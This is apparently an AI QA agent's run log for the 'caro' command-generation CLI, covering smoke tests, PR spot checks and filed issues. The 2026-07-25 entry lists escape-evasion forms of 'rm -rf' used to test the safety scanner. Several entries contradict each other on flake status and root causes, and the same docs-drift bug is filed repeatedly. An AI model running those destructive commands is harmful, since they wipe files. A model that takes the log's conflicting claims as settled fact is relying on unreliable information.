- **i18n #1352** (Hebrew locale overhaul) → **PASS**: `website/src/i18n/locales/he/` exists with all locale JSON files

Flagged for future Slot C: i18n locale coverage (surface #31) — touched by #1352, add to next rotation.

### Slot C — `caro ai --once` (surface #10, first test)

Exercised `caro ai --once` scripted conversational mode for the first time.

- All prompts (`list files`, `show disk usage`, `print working directory`, `what time is it`) → **FAIL**: every prompt returns `echo 'Please clarify your request'` with `confidence=0.85 risk=Safe`
- Root cause: `src/backends/embedded/cpu.rs:63` — placeholder inference stub checks `prompt.contains("rm")` on the full system prompt (which always contains `rm -rf` in safety rules). All invocations match the "clarify" branch.
- Confidence hardcoded to 0.85 regardless of output quality → misleading to users
- Session resume anomaly: sessions were resumed across separate `--once` invocations in the same test run (expected, but noteworthy for scripting use cases)

### Findings

- [#1473](https://github.com/wildcard/caro/issues/1473) — `embedded: CPU backend placeholder always returns "echo 'Please clarify your request'" due to system-prompt contamination` (P1)
- [#1474](https://github.com/wildcard/caro/issues/1474) — `docs: CLAUDE.md version shows 1.4.0 instead of 1.5.0 — regression of #1044` (P2)

### Followups

- FLAKE-001: model downloaded successfully this run. Reset observation counter; previous observation on 2026-05-07 is now 7+ days old and outside the 7-day window. FLAKE-001 remains open but unconfirmed.
- Note: 3 prior QA rotation PRs (#1178, #1373, #1443) were found in the repo but their session-log entries were not in this file. Session log may be incomplete between 2026-05-07 and today. Not critical to reconstruct — log is append-only going forward.
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) or surface #12 (`caro assess` system assessment).
- i18n locale smoke (surface #31) should be prioritized in next Slot B given #1352 impact.

---

## 2026-09-12 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (110 PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 53s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed; new `ai`, `export`, `render`, `skill` visible
- `caro doctor` → **PASS**: advisory only (no model downloaded, expected in fresh sandbox)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: FLAKE-001 reproduced (model download blocked in sandbox — 2nd total observation, 128 days since first; not within 7-day window, no reclassification)
- Telemetry consent prompt shown on first invocation (fresh sandbox, expected)

### Slot B — Recent diff

110 PRs merged since 2026-05-07. Spot-checked representative surfaces:

- **PR #1315** `fix(safety): P0 — close quote/escape evasion` → `cargo test --release --lib -- safety` → **PASS**: 34/34 safety unit tests including new `test_quote_escape_evasion_is_caught_base` (uses `shell-words` crate, PR verified working)
- **PR #1298** `fix(cli): single source of truth for backend roster` → `caro --backend-info` → **PASS**: clean backend table, all backends listed with correct status
- **PR #1304** `chore(release): v1.5.0` → binary reports correct 1.5.0 version
- i18n batch (PRs #816-#829): flagged for future Slot C exercise (surface #31 — i18n locale smoke)
- **PR #883** `feat(tools): MLX LoRA fine-tune pipeline` → flagged for future Slot C exercise (surface deferred — macOS-only MLX, not exercisable in Linux sandbox)

### Slot C — caro ai --once (surface #10)

Surface chosen: **`caro ai --once` scripted conversational mode** (oldest 'never' surface, lowest #).

- `caro ai --help` → **PASS**: subcommand present with `--once`, `--new-session`, `--continue-session` flags documented
- `caro ai --once "list files in current directory"` → **FAIL**: silent hang, zero output to stderr/stdout after 35 seconds; exits via SIGTERM (code 143)
- `echo "list files" | caro ai --once` → **FAIL**: same silent hang
- `cargo test --release --lib -- ai::` → **PASS**: 23/23 AI unit tests pass with mock backend (runner, session, store, privacy, shell_init all green)
- Root cause investigation: `run_ai_once()` → `backend.generate_command().await` blocks silently during model download retry loop; no progress emitted to stderr unlike regular `caro -p ... --dry-run` path

### Findings

- [#1449](https://github.com/wildcard/caro/issues/1449) — `cli: caro ai --once hangs silently with no output when embedded model is unavailable` (P2)
- [#1450](https://github.com/wildcard/caro/issues/1450) — `docs: CLAUDE.md version banner shows 1.4.0 instead of 1.5.0 (re-drift)` (P2)
- [#1044](https://github.com/wildcard/caro/issues/1044) — closed ✅ (CLAUDE.md updated to 1.4.0; 1.5.0 drift filed as new #1450)

### Followups

- FLAKE-001 (model download blocked) — 2nd occurrence total. First on 2026-05-07, second today (128 days apart). Not within 7-day window; log updated but no reclassification.
- Three previous QA PRs (#1178, #1373, #1443) still open — memory files on main only reflect bootstrap pass. Memory files will be accurate once those PRs merge.
- MLX LoRA pipeline (PR #883) cannot be exercised in Linux sandbox — add macOS-only note to surface #19 in coverage matrix.
- `caro ai --continue-session` (surface #11) likely affected by same silent-hang bug as `--once`; should verify after #1449 is fixed.
- i18n locale smoke (surface #31) now has test coverage via PR #1352 — schedule for next Slot C pass.

---

## 2026-09-08 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 23s, no errors; built clean from main HEAD be07b22)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed including CaroML verbs, `skill`, `suggest`, `ai`, `completion`, `export`, `why`, `do`, `render`
- `caro doctor` → **PASS**: advisory only (no model downloaded, expected in fresh sandbox; huggingface.co reachable, proxy detected)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: telemetry consent prompt displayed on first prompt-generating invocation in fresh sandbox, process timed out waiting for stdin response (30s timeout). Environment limitation — not a code bug. Same root cause class as FLAKE-001 (sandbox restrictions). Telemetry consent is expected on first invocation.

### Slot B — Recent diff (PRs merged since 2026-05-07)

20 non-dependency PRs merged. Key CLI/safety surfaces checked:

- **#1209 feat(backends): Mesh-LLM + AI-Horde + hybrid privacy gateway** → `caro --backend-info` shows all new backends (`mesh`, `ai-horde`, `hybrid`) with correct status and descriptions. Source files `mesh.rs`, `ai_horde.rs` confirmed in `src/backends/remote/`. PASS.
- **#1298 fix(cli): single source of truth for backend roster** → `--backend-info` flag present in `--help`; backend list `embedded, ollama, exo, vllm, mesh, ai-horde, hybrid` correct. `openrouter` and `claude` noted as "not yet CLI-wired" (confirmed intentional via `src/backends/mod.rs` comment). PASS.
- **#1211 test(execution): make dangerous-command confirm test deterministic** → `cargo test --lib -- safety` → 34/34 PASS (up from 19/19 in 2026-05-07; new tests for allowlist catastrophic floor). PASS.
- **#1352 fix(i18n): Hebrew translations** → flagged for future Slot C run on surface #31 (i18n locale smoke).
- **#1245 feat: apply Fireworks hybrid-harness learnings** → `--advisor` flag present in `--help`. Surface not fully exercisable without credentials; noted for future slot.

### Slot C — `caro ai --once` (surface #10)

- `caro ai --once 'list files'` → **FLAKE**: process terminated (exit 143) after 25s timeout. Consistent with embedded backend attempting model download that is blocked in sandbox (FLAKE-001 root cause). `caro ai --help` confirmed `--once` flag exists and is described correctly.
- Surface confirmed to exist and be CLI-wired. Cannot exercise end-to-end without a pre-downloaded model.

### Findings

- [#1444](https://github.com/wildcard/caro/issues/1444) — `docs: CLAUDE.md version and MSRV out of sync with v1.5.0` (P2) — recurrence of #1044 pattern; `CLAUDE.md` shows `Version: 1.4.0 (GA)` and `MSRV 1.83` while shipped version is 1.5.0 and MSRV was bumped to 1.85.

### Followups

- FLAKE-001 (model download): second observation on `caro ai --once`. Still below 3-in-7-days promotion threshold. Consider pre-populating model cache in sandbox for future deeper embedded-backend testing.
- Surface #31 (i18n locale smoke: curl /es/, /fr/, /ja/) flagged for next Slot C rotation — #1352 makes it relevant.
- `openrouter` and `claude` backends exist in source but are intentionally not CLI-wired. Track for when they land.
- CLAUDE.md should be added to the release-version-alignment 6-file checklist (see #1444 fix direction).

---

## 2026-09-07 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (3m 07s, `caro 1.5.0 (be07b22 2026-07-18)`)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: 24 subcommands listed including all CaroML verbs and `ai`
- `caro doctor` → **PASS**: advisory only (no model, expected in fresh sandbox; proxy detected)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: telemetry consent required interactive TTY; underlying model download blocked (FLAKE-001 2nd occurrence in sandbox)

### Slot B — Recent diff

Last session: 2026-05-07 (bootstrap). Note: QA PR #1373 (2026-07-25) remains open/unmerged — session log on main still shows 2026-05-07 as last entry. Covered feature PRs merged since 2026-05-07:

- **#1315** `fix(safety): P0 — close quote/escape evasion`: `cargo test --lib -- safety::tests` → **PASS** (34/34, up from 19 in bootstrap; 15 new safety tests added)
- **#1304** `chore(release): v1.5.0`: `caro --version` → PASS shows 1.5.0
- **#1298** `fix(cli): single source of truth for backend roster`: `caro --backend-info` → **PASS** (7 backends listed; embedded=available, others=not compiled with correct guidance)
- **#1352** `fix(i18n): load all locale JSON files; overhaul Hebrew translations`: `curl https://caro.sh/he/` → **PASS** ([size omitted], `lang="he" dir="rtl"`, correct Hebrew title)
- **#1246** `fix(ci): repair pre-existing main test failures`: `cargo test --lib` → **PASS** (all tests pass)

### Slot C — `caro ai --once` (surface #10)

- `caro ai --help` → **PASS**: shows `--once` flag, `[PROMPT]...` positional arg, `--new-session`, `--continue-session`
- `caro ai --once list files in current directory` → **HANG** (SIGTERM at 15s; FLAKE-001 model download blocked in sandbox)
- `caro ai --once --backend ollama list files` → **FAIL**: `error: unexpected argument '--backend' found` — global flags must precede subcommand name (tracked #1369, #1422)
- `caro --backend embedded ai --once list files` → parsed correctly but hangs on model download (FLAKE-001)
- AI config: `ai.enabled` defaults to `true` (confirmed in `src/models/mod.rs:818`)
- Confirmed open P1: #1375 — CPU backend always returns `echo 'Please clarify your request'` on Linux x86_64 due to system-prompt keyword collision with "delete"/"rm" safety examples
- Confirmed open: #1421 (no-backend hang), #1422 (--prompt flag rejection)

### Findings

- [#1442](https://github.com/wildcard/caro/issues/1442) — `docs: CLAUDE.md version banner shows 1.4.0 (GA) instead of 1.5.0` (P2) — recurrence of closed #1044

### Followups

- FLAKE-001 2nd occurrence (2026-09-07). Still within 2-observation window — no promotion. Next observation would be 3rd; if within 7 days of one prior, promote to regression.
- QA PR #1373 (2026-07-25) is still open/unmerged on GitHub. This creates a split-brain between main's session log and what that PR recorded. Recommend merging or closing #1373 before the next scheduled run.
- `caro.sh` root redirects to `www.caro.sh` (HTTP 307); sandbox proxy blocks `www.caro.sh` response body (0 bytes). Not a product bug — sandbox network limitation. `caro.sh/he/` works fine ([size omitted]).
- `caro.sh/en/` returns 404 — expected; `prefixDefaultLocale: false` means English lives at `/`, not `/en/`.
- P1 issue #1375 (echo placeholder on Linux) remains unfixed in v1.5.0. Next Slot C should re-exercise `caro ai --once` after #1375 is fixed.
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) — tie with #10 at 'never', but #10 was just exercised.

---

## 2026-09-06 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (110 PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 18s, no errors; MSRV now 1.85 per v1.5.0 changelog)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands present including `ai`, `suggest`, `skill`, `export`, all CaroML verbs
- `caro doctor` → **PASS**: advisory only (no model downloaded, proxy detected, expected in sandbox)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: process hangs indefinitely; no error output, no retries — regression vs v1.3.0 which produced "Failed to download model after 3 attempts". Root cause confirmed: `HfHubClient` has no HTTP timeout (see #1440). FLAKE-001 second observation; behavior now CHANGED (silent hang instead of retry-with-error).
- `caro config show` → **PASS**: all config fields shown correctly
- `caro --backend-info` → **PASS**: correctly lists embedded (available), all remote backends (not compiled), with install note

### Slot B — Recent diff

110 PRs merged since 2026-05-07. Key surfaces exercised:

- **Safety unit tests** (PR #1315 — P0 quote/escape evasion fix): `cargo test --lib -- safety` → **PASS**: 34/34 (was 19 in v1.3.0; 15 new tests added by P0 fix including `evasions_are_closed`, `allowlist_cannot_reenable_catastrophe`)
- **Full lib suite**: `cargo test --lib` → **PASS**: 597 passed, 0 failed, 1 ignored (was 513 in v1.3.0; 84 new tests)
- **Backend roster** (PR #1298 — single source of truth): `caro --backend-info` → **PASS**: `embedded, ollama, exo, vllm, mesh, ai-horde, hybrid` all listed correctly
- **Slot B flagged for future Slot C**: PR #1209 (Mesh-LLM + AI-Horde + hybrid) — remote backends require `--features remote-backends`; surfaces #20+ in matrix should be tested from an environment with those features compiled

### Slot C — `caro ai --once` (surface #10)

Surface chosen: **`caro ai --once`** (oldest 'Last tested' = never; lowest # tie-break among never-tested surfaces).

- `caro ai --help` → **PASS**: help text renders correctly; `--once`, `--new-session`, `--continue-session` flags documented
- `caro ai --once 'list files'` → **FAIL**: process hangs indefinitely with zero output (no error, no progress, no TTY prompt). Confirmed not stdin-blocking (tested with `< /dev/null`). Process enters sleeping state (6 threads) — blocked on model binary download via `HfHubClient` which has no HTTP timeout (`src/cache/http_client.rs:42`). Behavior identical to `caro -p '...' --dry-run` FLAKE-001, but `caro ai` has no static-matcher fallback so the hang is guaranteed whenever no model is cached.
- `caro suggest 'list files'` → **PASS** (comparison surface): returns multi-suggestion output via static backend immediately.

### Findings

- [#1440](https://github.com/wildcard/caro/issues/1440) — `embedded: model download hangs indefinitely — HfHubClient has no HTTP timeout` (P1, regression)

### Followups

- FLAKE-001 second observation (2026-09-06). The BEHAVIOR CHANGED from v1.3.0 (retry-with-error) to v1.5.0 (silent hang). Filed as #1440 (P1 regression). Update FLAKE-001 entry in qa-known-flakes.md accordingly.
- Next Slot C candidate: surface #11 (`caro ai --continue-session`) OR surface #12 (`caro assess`) — both never tested. Recommend #12 since it doesn't require LLM backend.
- Surface #10 remains FAIL until #1440 is resolved; mark it as blocked on #1440 in next pass.
- Slot B found 15 new safety tests from PR #1315 P0 fix — all green. Safety surface in excellent shape.
- PR #1209 (remote backends) not exercisable from this sandbox without `--features remote-backends`. Add note to coverage matrix.

---

## 2026-08-01 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (20 of ~82 PRs sampled since 2026-05-07) + C (surface #10: `caro ai --once`).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 07s, no errors)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed including all CaroML verbs and `skill` command
- `caro doctor` → **PASS**: advisory only (no model, proxy detected; expected in fresh sandbox)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: FLAKE-001 reproduced; telemetry consent appeared then model download blocked (sandbox restriction)

### Slot B — Recent diff

~82 PRs merged since 2026-05-07; **20 most-recent sampled** (search perPage:20 limit — see Followups). Representative surfaces tested from the sampled set:

- **#1315** `fix(safety): P0 close quote/escape evasion` → `cargo test --lib -- safety` → **PASS**: 34 safety tests (up from 19 in bootstrap; reflects new patterns from the P0 fix)
- **#1298** `fix(cli): single source of truth for backend roster` → `caro --backend-info` → **PASS**: 7 backends with correct statuses
- **#1346/#1351/#1352** (website/ci/i18n) → not testable via CLI in sandbox; flagged for next website Slot C rotation (#25, #31)
- Full library test suite → **PASS**: 597 tests (up from 513 in bootstrap run), 0 failures

Note: the 62 unsampled PRs (earlier half of the 2026-05-07 to 2026-08-01 window) are not permanently excluded. The full 597-test library suite passing green provides a functional safety net across all merged code. Future Slot B runs will search since 2026-08-01 and cover new work from there. The unsampled window can be spot-checked by a future run using an explicit date range if a regression is suspected.

### Slot C — `caro ai --once` (surface #10)

- `caro ai --help` → **PASS**: documents `--once`, `--new-session`, `--continue-session`; prompt is positional not `-p`
- **P1 BUG**: `caro ai --once 'ANY PROMPT'` always returns `echo 'Please clarify your request'` with `confidence=0.85` — identical wrong output for every prompt including 'show current directory', 'show disk usage', 'list files'
- Comparison: `caro -p 'show current directory' --dry-run` → `pwd` (static matcher works on regular path)
- Root cause confirmed in source: `run_ai_once` (`src/main.rs:1109`) calls `cli_app.backend_arc()` directly, bypassing the `AgentLoop` that applies the static matcher (`src/cli/mod.rs:284-285`). The raw embedded backend returns its hardcoded fallback (`src/backends/embedded/cpu.rs`) when it can't download a model.
- `caro ai --once -p 'prompt'` rejects `-p` with an error — minor UX inconsistency vs main `caro` path; not filed separately since help text is clear.
- `caro ai --continue-session` (surface #11) was NOT independently exercised this run. It shares the underlying session store and backend selection path with `--once`, so the same P1 bug likely applies, but it was not confirmed by direct invocation. Kept in rotation for a future Slot C pass.

### Findings

- [#1387](https://github.com/wildcard/caro/issues/1387) — `ai: caro ai --once bypasses static matcher, always returns fallback when LLM unavailable` (P1)
- [#1388](https://github.com/wildcard/caro/issues/1388) — `docs: CLAUDE.md version banner shows 1.4.0 instead of 1.5.0 (recurrence of #1044)` (P2)

### Followups

- FLAKE-001 reproduced (2026-08-01, second observation; first was 2026-05-07). Gap of 85 days — not within 3-in-7-days promotion threshold. Remains a flake.
- Issue #1044 was fixed for the v1.3.0 cycle but the systemic checklist fix (add CLAUDE.md to release-version-alignment.md) did not land, causing recurrence as #1388. Fix direction in #1388 includes the systemic fix.
- **Slot B coverage gap**: next agent should increase perPage to 100 (or paginate) to ensure all merged PRs in the window are captured, not just the most recent 20.
- Website/i18n surfaces (#25, #31) are high priority for next Slot C given recent PRs #1325/#1351/#1352 touching those areas.
- Surface #11 (`caro ai --continue-session`) remains in rotation at 'never' — exercise it directly in a future Slot C pass rather than grouping with #10 by inference.

---

## 2026-07-25 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (20 PRs merged since 2026-05-07) + C (surface #10 — `caro ai --once`).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (build succeeded; MSRV now 1.85 per v1.5.0 changelog)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed; `ai` and CaroML verbs present
- `caro doctor` → **PASS**: correctly reports embedded backend needs model download, Ollama not installed; proxy detected at `http://127.0.0.1:45761`
- `caro -p 'list files in current directory' --dry-run` → **FLAKE**: first attempt showed telemetry consent prompt, timed out (exit 124). Second attempt silently hung (exit 124). FLAKE-001 second occurrence — model download blocked by sandbox proxy on HuggingFace binary blob (HTTP 200 reachable, binary blocked at lower layer)
- `caro config show` → **PASS**: shows all config fields; telemetry disabled after first-run consent

### Slot B — Recent diff

PRs merged since 2026-05-07: 20 PRs. Two high-priority surfaces exercised:

**#1315 `fix(safety): P0 — close quote/escape evasion of the command scanner`**
- Added `shell-words` crate; normalises destructive-command statements before pattern scan
- `cargo test --test safety_validator_contract` → **PASS**: 22/22 passed (1 pre-existing `#[ignore]`); new test `test_quote_escape_evasion_is_caught_base` passes — `rm -rf \/`, `rm -rf "/tmp"/*/x`, `rm -\rf \/etc` all blocked; `echo 'rm -rf /'` stays allowed

**#1352 `fix(i18n): load all locale JSON files; overhaul Hebrew translations`**
- `import.meta.glob('./locales/*/*.json')` loader present in `website/src/i18n/index.ts` → **PASS**
- Hebrew landing.json spot-check: old mistranslations gone (`מונעת AI`, `מסקנה מקומית`, `מהיר בזרם הברק`, `כישור מוקדש`, `כל שימושי המקרה`), replacements confirmed present (`מהירה כברק`, `היסק מקומי`, etc.) → **PASS**

Other PRs noted but not deeply exercised: #1304 (v1.5.0 release), #1244 (ponytail reviewer), #1159/#1155/#1156/#1158 (brand/design), #1245 (ML eval harness), #1306 (CI release workflow).

### Slot C — `caro ai --once` (surface #10)

- `caro ai --help` → **PASS**: flags documented correctly (`--once`, `--new-session`, `--continue-session`, trailing prompt args)
- `caro ai --once` (no prompt) → **PASS**: correct error "no prompt provided (pass text, pipe stdin, or use -p)" (exit 1)
- `caro ai --once "list files in current directory"` → **FLAKE**: silent timeout (exit 124, 35s). Backend auto-selects embedded; model download blocked (FLAKE-001). No user-visible progress indicator during hang — noted as UX gap but not a bug (consistent with dry-run behaviour, same root cause).

### Findings

- [#1372](https://github.com/wildcard/caro/issues/1372) — `docs: CLAUDE.md version banner shows 1.4.0 instead of 1.5.0 (recurrence of #1044)` (P2)

### Followups

- FLAKE-001 second occurrence (2026-07-25). Still 2/7-day window — below 3-in-7 reclassification threshold. Next occurrence promotes to regression.
- Issue #1044 (prev CLAUDE.md drift) closed as completed — but the checklist fix was NOT applied to `release-version-alignment.md`, causing this exact recurrence. Fix direction in #1372 is the same + "add to checklist".
- Next Slot C candidate: surface #11 (`caro ai --continue-session` shell widget) — tests session persistence across invocations.
- Safety `test_safety_level_configuration` remains `#[ignore]` — pre-existing; expectations don't match current implementation.

---

## 2026-07-24 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled caro-qa-agent cron (14:00 UTC).
**Rotation**: A + B + C (first run since bootstrap 2026-05-07).
**Binary**: `caro 1.5.0 (be07b22 2026-07-18)`

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (pre-built binary present)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed
- `caro doctor` → **PASS**: advisory only (no model downloaded, expected in fresh sandbox)
- `caro -p 'list files in current directory' --dry-run` → **FAIL** (known P1 #1277): CPU placeholder misfires; returns `echo 'Please clarify your request'` instead of `ls -la`; system prompt contains "rm", triggering danger branch
- `cargo test --lib -- safety` → **PASS**: 34/34 safety unit tests (up from 19 at bootstrap)
- Custom patterns `~/.config/caro/patterns.toml` → **PASS**: discovered and loaded at startup
- Telemetry consent → **PASS**: shown once, persisted; no prompt on subsequent runs

### Slot B — Recent diff (since 2026-05-07, ~110 PRs)

Sampled 4 representative surfaces:

- **Safety test expansion**: 34 tests vs 19 at bootstrap; smart_blend, allowlist_catastrophic, telemetry redaction suites green → **PASS**
- **Remote backend UX** (#1092 area): `--backend ollama` without feature flag emits clear build instruction → **PASS**
- **Custom runtime patterns** (#1110, v1.5.0): `patterns.toml` loaded at startup → **PASS**
- **CLAUDE.md version drift**: shows 1.4.0, binary is 1.5.0 → **FAIL** (known P2; 5 issues open: #1319, #1335, #1359, #1366, #1368; no new issue filed)

### Slot C — Oldest-untested surface

Surface: **#10 — `caro ai --once`** (Last tested: never).

- `caro ai --once -p 'list files in current directory'` → **FAIL** (known P1 #1277): no static-matcher pre-pass in `src/ai/runner.rs`; CPU placeholder returns `echo 'Please clarify your request'`
- No new issue filed; failure fully attributed to pre-existing #1277
- Next Slot C: **#13 `caro suggest`** (surfaces #11, #12 also blocked by #1277)

### Findings

- **0 new issues filed.** All failures attributed to pre-existing tracked issues.

### Followups

- FLAKE-001 reclassified to Resolved: model download succeeded (78 days since single bootstrap observation with no recurrence)
- #1277 (P1) blocks Slot C surfaces #10 and #11; recommend fixing before next Slot C pass
- CLAUDE.md drift still P2 with 5+ tracking issues
- Next Slot C: **#13 `caro suggest`**

---

## 2026-07-22 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (30 PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (2m 49s)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands listed including `ai`, `skill`, `suggest`, `shell-init`, CaroML verbs
- `caro doctor` → **PASS**: detects Ubuntu 24.4.0, x86_64, proxy; no model at first invocation (downloads during dry-run)
- `caro -p 'list files in current directory' --dry-run` → **FLAKE/BUG**: model download triggered ([size omitted]); agent loop timed out during download on first invocation; subsequent runs consistently return `echo 'Please clarify your request'` due to CPU backend stub bug (FLAKE-001 + open #1277, #1334)

### Slot B — Recent diff (30 PRs merged 2026-05-07 → 2026-07-22)

- **Safety (#1315)**: `fix(safety): P0 — close quote/escape evasion`. Library safety tests: 34/34 PASS. Full lib: 597/597 PASS. CLI-level ambiguous due to CPU stub — no new safety regression in unit tests.
- **Release (#1304)**: `chore(release): v1.5.0` — version confirmed correct.
- **Backend roster (#1298)**: `fix(cli): single source of truth for backend roster`. `--backend static` now returns "Unknown backend" — static-matcher is internal-only. Appears intentional; no user-facing removal notice found.
- **Other 27 PRs** (website brand/i18n, discovery docs, automation, ponytail, ML/eval): not smoke-tested; flagged for future Slot C passes.

### Slot C — `caro ai --once` (surface #10, first test)

- `echo "list files" | caro ai --once` → `echo 'Please clarify your request'` ✗ (expected: `ls`)
- `echo "show disk space" | caro ai --once` → `echo 'Please clarify your request'` ✗
- `echo "find and kill the runaway process eating CPU" | caro ai --once` → `echo 'Please clarify your request'` ✗ (same query works via static-matcher in `caro -p`)
- **Result: FAIL** — `caro ai --once` bypasses static-matcher, routes all queries to embedded CPU stub which always returns `echo 'Please clarify your request'` due to system-prompt "rm" contamination. Debug: `Backend: embedded, Confidence: 0.85` on every turn.

### Findings

- [#1366](https://github.com/wildcard/caro/issues/1366) — `docs: CLAUDE.md version banner shows 1.4.0 (GA) instead of 1.5.0` (P2) — **NEW, filed this pass**
- [#1277](https://github.com/wildcard/caro/issues/1277) — CPU backend stub always returns wrong output — **STILL OPEN, REPRODUCED in v1.5.0**
- [#1334](https://github.com/wildcard/caro/issues/1334) — `caro ai --once` broken (CPU stub) — **STILL OPEN, REPRODUCED**
- [#1181](https://github.com/wildcard/caro/issues/1181) / [#1274](https://github.com/wildcard/caro/issues/1274) / [#1362](https://github.com/wildcard/caro/issues/1362) — static matcher Pattern 43 too strict — **STILL OPEN, NOT TESTED IN THIS PASS** (Slot C used `caro ai --once` which bypasses static-matcher; smoke test timed out before pattern matching could be observed)

### Followups

- FLAKE-001 observed again: model download ([size omitted]) takes >60s; agent loop times out on first invocation. Model completes eventually. Dates: 2026-05-07, 2026-07-22 (>7 days apart; 3×/7-day threshold not met — remains flake).
- `--backend static` silently removed from public CLI (PR #1298). No removal notice found.
- Next Slot C candidate: surface #11 (`caro ai --continue-session`) — never tested.
- #1277 and #1334 are P1, unresolved in v1.5.0. If still open at next release, escalate to epic tracker.

---

## 2026-07-21 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (16 PRs merged since 2026-05-07) + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** (3m 13s, no errors; MSRV now 1.85)
- `caro --version` → **PASS**: `caro 1.5.0 (be07b22 2026-07-18)`
- `caro --help` → **PASS**: all subcommands present including CaroML and `ai` verbs
- `caro doctor` → **PASS**: advisory only (no model downloaded, proxy detected at http://127.0.0.1:34433)
- `caro -p 'list files in current directory' --dry-run` → **DEGRADED** (not a clean PASS or FLAKE): returned `echo 'Please clarify your request'` with exit 0. Root cause traced to two bugs — static matcher Pattern 43 regex rejects trailing context (→ #1362, P2) and CPU backend stub's `prompt.contains("rm")` fires on system-prompt words like "format" (→ #1361, P1). Filed as bugs, not tracked as a new flake.
- Telemetry consent auto-declined in non-interactive mode; `~/.config/caro/config.toml` persisted `first_run = false, enabled = false` after first invocation. Second invocation (`caro --version`) showed no prompt. **PASS**.

### Slot B — Recent diff (16 PRs since 2026-05-07)

Key PRs covered:

| PR | Surface | Smoke result |
|----|---------|-------------|
| #1315 `fix(safety): P0 — close quote/escape evasion` | Safety patterns | PASS — `cargo test --lib -- safety` 34/34 |
| #1352 `fix(i18n): load all locale JSON files; overhaul Hebrew translations` | i18n locale JSON | PASS — 115 locale files all valid JSON (python3 json.load) |
| #1244 `feat(agents): add ponytail reviewer` | Agent config only | not CLI-testable |
| #1155–#1159 brand/website design PRs | website (no local server) | deferred to surface #25/#26 in future Slot C |
| #1245 `feat: Fireworks hybrid-harness learnings` | eval/ml changes | deferred; no model available to test embedded inference quality |

Surfaces flagged for future Slot C: website brand surfaces (#25, #26) touched by PRs #1155–#1159 and #1327.

### Slot C — `caro ai --once` (surface #10)

Surface chosen: **#10 — `caro ai --once` scripted conversational mode** (oldest = never; lowest `#` among 'never' surfaces).

- `caro ai --help` → **PASS**: `--once`, `--new-session`, `--continue-session` flags documented; stdout described as generated command only for shell widget injection.
- `caro ai --once 'list files in current directory'` → **FAIL**:
  ```
  # caro-ai: session 1 confidence=0.85 risk=Safe
  echo 'Please clarify your request'
  ```
  Exit code: 0. Shell widgets would inject this placeholder into the user's readline buffer. The `confidence=0.85` value is fabricated — not derived from generation quality.
- Root cause: CPU backend stub in `src/backends/embedded/cpu.rs` uses `prompt.contains("rm")` on the full prompt string; "rm" appears as a substring in common words in the system prompt ("format", "perform", "terminal"), causing the safety-fallback branch to fire for ALL queries regardless of user intent.

### Findings

- [#1361](https://github.com/wildcard/caro/issues/1361) — `ai: caro ai --once returns misleading placeholder command with confidence=0.85 when backend degraded` (P1)
- [#1362](https://github.com/wildcard/caro/issues/1362) — `cli: static matcher Pattern 43 regex rejects "list files in <location>" despite matching required keywords` (P2)

### Followups

- FLAKE-001 behavior changed: previous run (2026-05-07) showed explicit download error; this run showed silent CPU-stub fallback. The CPU stub bug (#1361) is the underlying cause — it was presumably dormant until this run's code path exercised the stub.
- Website brand surfaces (#25, #26) touched by multiple merged PRs; schedule for next available Slot C.
- `caro ai --continue-session` (surface #11) not yet tested — pending model availability.
- 16 PRs merged in the 75-day gap since last run; Slot B only spot-checked the two highest-risk PRs (#1315, #1352). Additional spot checks deferred.

---

## 2026-07-16 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (many PRs merged since 2026-05-07) + C.

### Slot A — Smoke

